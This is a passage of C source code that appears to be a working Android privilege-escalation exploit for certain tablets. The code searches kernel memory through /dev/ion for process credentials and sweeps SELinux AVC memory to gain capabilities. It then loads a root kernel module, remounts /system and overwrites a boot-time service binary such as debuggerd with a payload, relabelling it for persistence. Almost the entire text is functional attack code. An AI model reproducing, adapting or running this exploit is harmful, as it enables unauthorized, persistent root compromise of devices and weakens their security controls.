    FILE *f = fopen(path, "r");
    if (!f) return 0;
    size_t n = fread(out, 1, sz - 1, f);
    fclose(f);
    out[n] = 0;
    while (n && (out[n-1] == '\n' || out[n-1] == '\r')) out[--n] = 0;
    return n > 0;
}

/* rc paths worth reading, in order */
static int rc_paths(char paths[][512], int max)
{
    int n = 0;
    snprintf(paths[n++], 512, "/init.rc");
    char hw[128] = {0};
    if (read_prop("ro.hardware", hw, sizeof hw) && hw[0])
        snprintf(paths[n++], 512, "/init.%s.rc", hw);
    /* the file exists whether or not the property was readable */
    if (access("/init.pxa1928.rc", F_OK) == 0)
        snprintf(paths[n++], 512, "/init.pxa1928.rc");
    return n > max ? max : n;
}

/* Is this path something init starts? Existence alone is not enough: the whole
 * point is that init execs it at boot, in a `class main` stanza. */
static int target_is_usable(const char *path)
{
    if (access(path, F_OK) != 0) return 0;

    char rcs[3][512];
    int nrc = rc_paths(rcs, 3);
    int readable = 0;

    for (int r = 0; r < nrc; r++) {
        FILE *f = fopen(rcs[r], "r");
        if (!f) continue;
        readable++;
        char line[512];
        int is_service = 0;
        while (fgets(line, sizeof line, f)) {
            if (!strncmp(line, "service ", 8)) {
                /* The path has to end where the token ends. A plain strstr
                 * matched "debuggerd64" as a hit for "debuggerd": measured with
                 * a synthetic rc where only the 64-bit service existed, the
                 * predicate reported debuggerd usable and would have replaced a
                 * file nothing runs. */
                const char *p = strstr(line, path);
                size_t len = strlen(path);
                is_service = p && (p[len] == ' ' || p[len] == '\n' ||
                                   p[len] == '\r' || p[len] == 0);
            } else if (is_service && !strncmp(line, "    class ", 10)) {
                /* Only a `class main` service is started by class_start main at
                 * boot. Measured: the first version returned "usable" for a
                 * stanza under `class late_start`, because it set the "found"
                 * flag on the service line and never cleared it. Returning from
                 * the class branch is what makes the answer mean what it says. */
                if (strstr(line, "main")) { fclose(f); return 1; }
                is_service = 0;
            } else if (line[0] != ' ' && line[0] != '\n') {
                is_service = 0;
            }
        }
        fclose(f);
    }

    if (!readable) {
        /* init.rc is 0640 root; before root is obtained it cannot be read, and
         * at that point nothing has been written yet either. Treat unreadable
         * as "no opinion": fall back to existence, which is what the earlier
         * runs relied on. */
        say("hook: no readable rc, choosing by existence: %s\n", path);
        return 1;
    }
    return 0;      /* named but no `class main`, or not named at all */
}

/* Pick the target once, before anything is written. */
static void choose_hook_target(void)
{
    for (int i = 0; hook_targets[i].path; i++) {
        if (target_is_usable(hook_targets[i].path)) {
            HOOK_PATH = hook_targets[i].path;
            HOOK_REAL = hook_targets[i].real;
            say("hook: target=%s (real=%s)\n", HOOK_PATH, HOOK_REAL);
            return;
        }
    }
    say("hook: no usable service path; nothing will be written\n");
    HOOK_PATH = NULL;
    HOOK_REAL = NULL;
}

static int be_root(void);

/* The label repair has to be reachable from the already-rooted path too.
 *
 * install_hook only runs on a unit that is not yet rooted, and it is
 * idempotent about the saved copy: once debuggerd.real exists it is left
 * alone. So a unit hooked by an older build keeps its wrong label even after
 * this one runs. Measured: stripping the label back to system_file and then
 * running `all` on a rooted unit re-rooted fine but left debuggerd.real as
 * u:object_r:system_file:s0, because the short path returns before the hook
 * code. This function is what those units run instead. */
static void ensure_real_label(void)
{
    if (!HOOK_REAL || access(HOOK_REAL, F_OK) != 0) return;
    /* The label to restore belongs to the target, not to debuggerd: calibinit.sh
     * has no exec type of its own in the record, so there is nothing to put back
     * and the table says so by leaving exec_type NULL. */
    const char *want = NULL;
    for (int i = 0; hook_targets[i].path; i++)
        if (hook_targets[i].path == HOOK_PATH) { want = hook_targets[i].exec_type; break; }
    if (!want) { say("label: %s has no exec type to restore\n", HOOK_REAL); return; }

    { char cur[128] = {0};
      if (getxattr(HOOK_REAL, "security.selinux", cur, sizeof cur - 1) > 0) {
          if (strstr(cur, "debuggerd_exec")) { say("label: %s already correct\n", HOOK_REAL); return; }
          say("label: %s carries %s; fixing\n", HOOK_REAL, cur);
      } }

    static const char *blocks[] = {
        "/dev/block/platform/soc.1/by-name/system",
        "/dev/block/by-name/system",
        NULL
    };
    int blk = -1;
    for (int i = 0; blocks[i]; i++) {
        blk = open(blocks[i], O_RDWR);
        if (blk >= 0) break;
    }
    if (blk < 0) { say("label: no system block device (errno=%d)\n", errno); return; }
    ioctl(blk, BLKROSET, &(int){0});
    if (mount(NULL, "/system", NULL, MS_REMOUNT, NULL) != 0) {
        say("label: remount rw failed: %s\n", strerror(errno));
        close(blk);
        return;
    }
    set_selinux_label(HOOK_REAL, want);
    sync();
    ioctl(blk, BLKROSET, &(int){1});
    mount(NULL, "/system", NULL, MS_REMOUNT | MS_RDONLY, NULL);
    close(blk);
}

static int install_hook(void)
{
    if (g_pl_len <= 0 || !g_pl_buf) { say("hook: payload was not preloaded\n"); return 0; }
    if (be_root() != 0) { say("hook: no root\n"); return 0; }

    /* now that init.rc is readable, decide which file to replace */
    choose_hook_target();
    if (!HOOK_PATH) return 0;

    /* The by-name path differs between the two models: measured, BS has
     * /dev/block/platform/soc.1/by-name and no /dev/block/by-name. Try both,
     * because the APK has to serve either unit without a flag. */
    static const char *blocks[] = {
        "/dev/block/platform/soc.1/by-name/system",
        "/dev/block/platform/*/by-name/system",          /* glob is not used below */
        "/dev/block/by-name/system",
        NULL
    };
    int blk = -1; const char *used = NULL;
    for (int i = 0; blocks[i]; i++) {
        if (blocks[i][0] == '/' && strstr(blocks[i], "*")) continue;
        blk = open(blocks[i], O_RDWR);
        if (blk >= 0) { used = blocks[i]; break; }
    }
    if (blk < 0) { say("hook: no system block device (errno=%d)\n", errno); return 0; }
    say("hook: block=%s\n", used);
    ioctl(blk, BLKROSET, &(int){0});
    if (mount(NULL, "/system", NULL, MS_REMOUNT, NULL) != 0) {
        say("hook: remount rw: %s\n", strerror(errno));
        close(blk);
        return 0;
    }
    say("hook: /system is rw\n");

    mkdir("/system/lib/modules", 0755);
    if (g_ko_len > 0) put_buf("/system/lib/modules/myroot.ko", g_ko_buf, g_ko_len, 0644);
    else say("hook: module missing, cannot persist\n");

    if (access(HOOK_REAL, F_OK) != 0) {
        if (put(HOOK_REAL, HOOK_PATH, 0755) != 0) {
            say("hook: cannot save the original; aborting to avoid losing it\n");
            ioctl(blk, BLKROSET, &(int){1});
            mount(NULL, "/system", NULL, MS_REMOUNT | MS_RDONLY, NULL);
            close(blk);
            return 0;
        }
    }
    /* Measured: without this the copy keeps the payload's label, so when the
     * payload forks and execs it the kernel logs
     *   avc: denied { execute_no_trans } path="/system/bin/debuggerd.real"
     *   scontext=u:r:kernel:s0 tcontext=u:object_r:system_file:s0
     * and the real daemon starts outside debuggerd's domain. Giving the copy
     * the original exec type puts the daemon back where init expects it.
     *
     * The label is set outside the guard above on purpose. A run that dies
     * between the copy and the label leaves a correctly named file with the
     * wrong type, and the next run would skip it because the file now exists.
     * Measured: the tablet does reboot mid-install often enough for that to
     * matter, so this step has to be repeatable rather than once.
     *
     * calibinit.sh carries no exec type of its own in the earlier BR2 record, so
     * there is nothing to restore for it; the target table says so by leaving
     * exec_type NULL. */
    { const char *et = NULL;
      for (int i = 0; hook_targets[i].path; i++)
          if (hook_targets[i].path == HOOK_PATH) { et = hook_targets[i].exec_type; break; }
      if (et) set_selinux_label(HOOK_REAL, et);
      else say("hook: %s has no exec type to restore\n", HOOK_REAL); }
    if (put_buf(HOOK_PATH, g_pl_buf, g_pl_len, 0755) != 0) {
        say("hook: payload copy FAILED; leaving the original in place\n");
        ioctl(blk, BLKROSET, &(int){1});
        mount(NULL, "/system", NULL, MS_REMOUNT | MS_RDONLY, NULL);
        close(blk);
        return 0;
    }
    set_selinux_label(HOOK_PATH, "u:object_r:system_file:s0");

    { struct stat st;
      const char *c[] = { "/system/lib/modules/myroot.ko", HOOK_PATH, HOOK_REAL, NULL };
      for (int i = 0; c[i]; i++)
          if (stat(c[i], &st) == 0)
              say("hook: %-38s %lld bytes\n", c[i], (long long)st.st_size);
          else
              say("hook: %-38s MISSING\n", c[i]); }

    sync();
    ioctl(blk, BLKROSET, &(int){1});
    mount(NULL, "/system", NULL, MS_REMOUNT | MS_RDONLY, NULL);
    say("hook: /system back to ro\n");
    close(blk);
    return 1;
}

int main(int argc, char **argv)
{
    LOG = stdout; setbuf(LOG, NULL);
    /* /data/local/tmp is writable by the shell context, which is where the
     * first-root run happens; an app process cannot create it there, so the
     * mirror is skipped when the open fails. */
    g_FILELOG = fopen("/data/local/tmp/charepa_try.log", "w");
    if (g_FILELOG) setbuf(g_FILELOG, NULL);
    say("charepa pid=%d uid=%d\n", getpid(), getuid());
    {   /* the alphabet comes from this process's own cap_bset */
        FILE *st = fopen("/proc/self/status", "r");
        if (st) {
            char l[256];
            while (fgets(l, sizeof l, st))
                if (!strncmp(l, "CapBnd:", 7)) say("  %s", l);
            fclose(st);
        }
    }

    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
        rl.rlim_cur = rl.rlim_max;
        setrlimit(RLIMIT_NOFILE, &rl);
        getrlimit(RLIMIT_NOFILE, &rl);
        say("fds soft=%lu hard=%lu\n", (unsigned long)rl.rlim_cur, (unsigned long)rl.rlim_max);
    }
    if (rl.rlim_cur <= ALPHA_FD) { say("cannot hold fd %d\n", ALPHA_FD); return 1; }

    int raw = open("/dev/ion", O_RDWR);
    if (raw < 0) { say("open(/dev/ion) errno=%d (%s)\n", errno, strerror(errno)); return 1; }
    ionfd = fcntl(raw, F_DUPFD, ION_SLOT);
    if (ionfd < 0) ionfd = raw; else close(raw);
    say("ion fd=%d\n", ionfd);

    preload_chain();
    read_iomem();

    if (argc >= 2 && !strcmp(argv[1], "validate")) return cmd_validate();
    if (argc >= 2 && !strcmp(argv[1], "info")) return cmd_info();

    /* A unit that has already been rooted has /proc/myroot, and the module is
     * loaded at boot by the hook. There is then nothing to sweep: one byte
     * through /proc/myroot replaces this process's credential with one cloned
     * from init_cred, which is all that "root" means here. Measured: the app's
     * own process carries CapBnd = 0, so the alphabet used by find_cred is
     * absent and every sweep ends with "RESULT no cred"; the path below is what
     * makes the app usable on a device that was rooted once. */
    { int p = open("/proc/myroot", O_WRONLY);
      if (p >= 0) {
          ssize_t w = write(p, "1", 1);
          close(p);
          if (w == 1) {
              say("already rooted: /proc/myroot accepted a write\n");
              say("uid=%d euid=%d capget=0x%08x\n", getuid(), geteuid(), eff_of(0));
              /* A unit hooked by an older build still needs its label repaired.
               * The target has to be chosen first: HOOK_REAL still points at
               * debuggerd here, so on a unit that was hooked through
               * calibinit.sh this would look at a .real that does not exist and
               * silently do nothing. Measured on BS the default is correct, but
               * the choice is what makes either unit work. */
              choose_hook_target();
              ensure_real_label();
              say("RESULT ROOT uid=%d (via /proc/myroot)\n", getuid());
              return getuid() == 0 ? 0 : 1;
          }
      } }

    u32 lo = g_ram_lo, hi = g_ram_hi;
    /* The store budget has to reach the node, and 2600 is not enough.
     *
     * Measured: runs that won used 392, 928, 1005 and 2415 stores, while runs
     * that spent 2069 and 2387 without a win then hit the 2600 cap and
     * reported "AVC budget spent ... AVC no win". The node moves between boots,
     * so the budget is not a tuning knob for a fixed window: it has to cover the
     * whole window, and the default is now what the successful runs used. */
    int window = 2048; long budget = 8000; u32 avclo = 0, avchi = 0;
    if (argc >= 4) { lo = (u32)strtoul(argv[2], NULL, 16); hi = (u32)strtoul(argv[3], NULL, 16); }
    if (argc >= 5) window = atoi(argv[4]);
    if (argc >= 6) budget = atol(argv[5]);
    if (argc >= 8) { avclo = (u32)strtoul(argv[6], NULL, 16); avchi = (u32)strtoul(argv[7], NULL, 16); }

    say("this writes on every match; the tablet may reboot\n");
    u64 cred = find_cred(lo, hi, window, 20000);
    if (!cred) { say("RESULT no cred\n"); return 1; }
    say("cred=0x%llx eff=0x%08x module_errno=%d\n",
        (unsigned long long)cred, eff_of(0), probe_module());

    /* Measured: some runs reach module_errno=8 straight out of find_cred, i.e.
     * CAP_SYS_MODULE already passes and there is no AVC denial to clear. The
     * AVC sweep writes thousands of words into unrelated kernel memory, and one
     * of those words can be a page of a file we depend on, so it is skipped
     * whenever the capability test already says yes. */
    int gate_errno = probe_module();
    if (gate_errno == 8) {
        say("capability already passes; skipping the AVC sweep\n");
    } else {
        if (!grant_avc(avclo, avchi, window, budget, cred)) {
            say("RESULT avc failed\n");
            return 1;
        }
        say("after avc: module_errno=%d (8 = capability check passed)\n", probe_module());
    }

    if (load_module() != 0) { say("RESULT module load failed\n"); return 1; }
    if (argc >= 2 && !strcmp(argv[1], "survey")) survey_boot();
    say("uid=%d euid=%d capget=0x%08x\n", getuid(), geteuid(), eff_of(0));

    { int p = open("/proc/myroot", O_WRONLY);
      if (p >= 0) {
          if (write(p, "1", 1) == 1) say("/proc/myroot accepted a write; uid=%d\n", getuid());
          close(p);
      } else say("/proc/myroot errno=%d\n", errno); }

    /* The return value matters. Measured: this call used to be discarded, so a
     * run whose hook failed (no usable service path, payload copy failed, or
     * /system would not remount) still printed "RESULT ROOT" and exited 0. The
     * device was then root until the next reboot and nothing came back, which
     * reads as a success in any log that greps for RESULT. Root in this boot
     * and persistence are different outcomes, so they get different lines and
     * different exit codes. */
    { int hooked = install_hook();
      if (hooked) {
          say("RESULT ROOT uid=%d eff=0x%08x (persistent)\n", getuid(), eff_of(0));
          return 0;
      }
      say("RESULT ROOT uid=%d but the hook failed; a reboot will not restore it\n",
          getuid());
      return 1; }
}
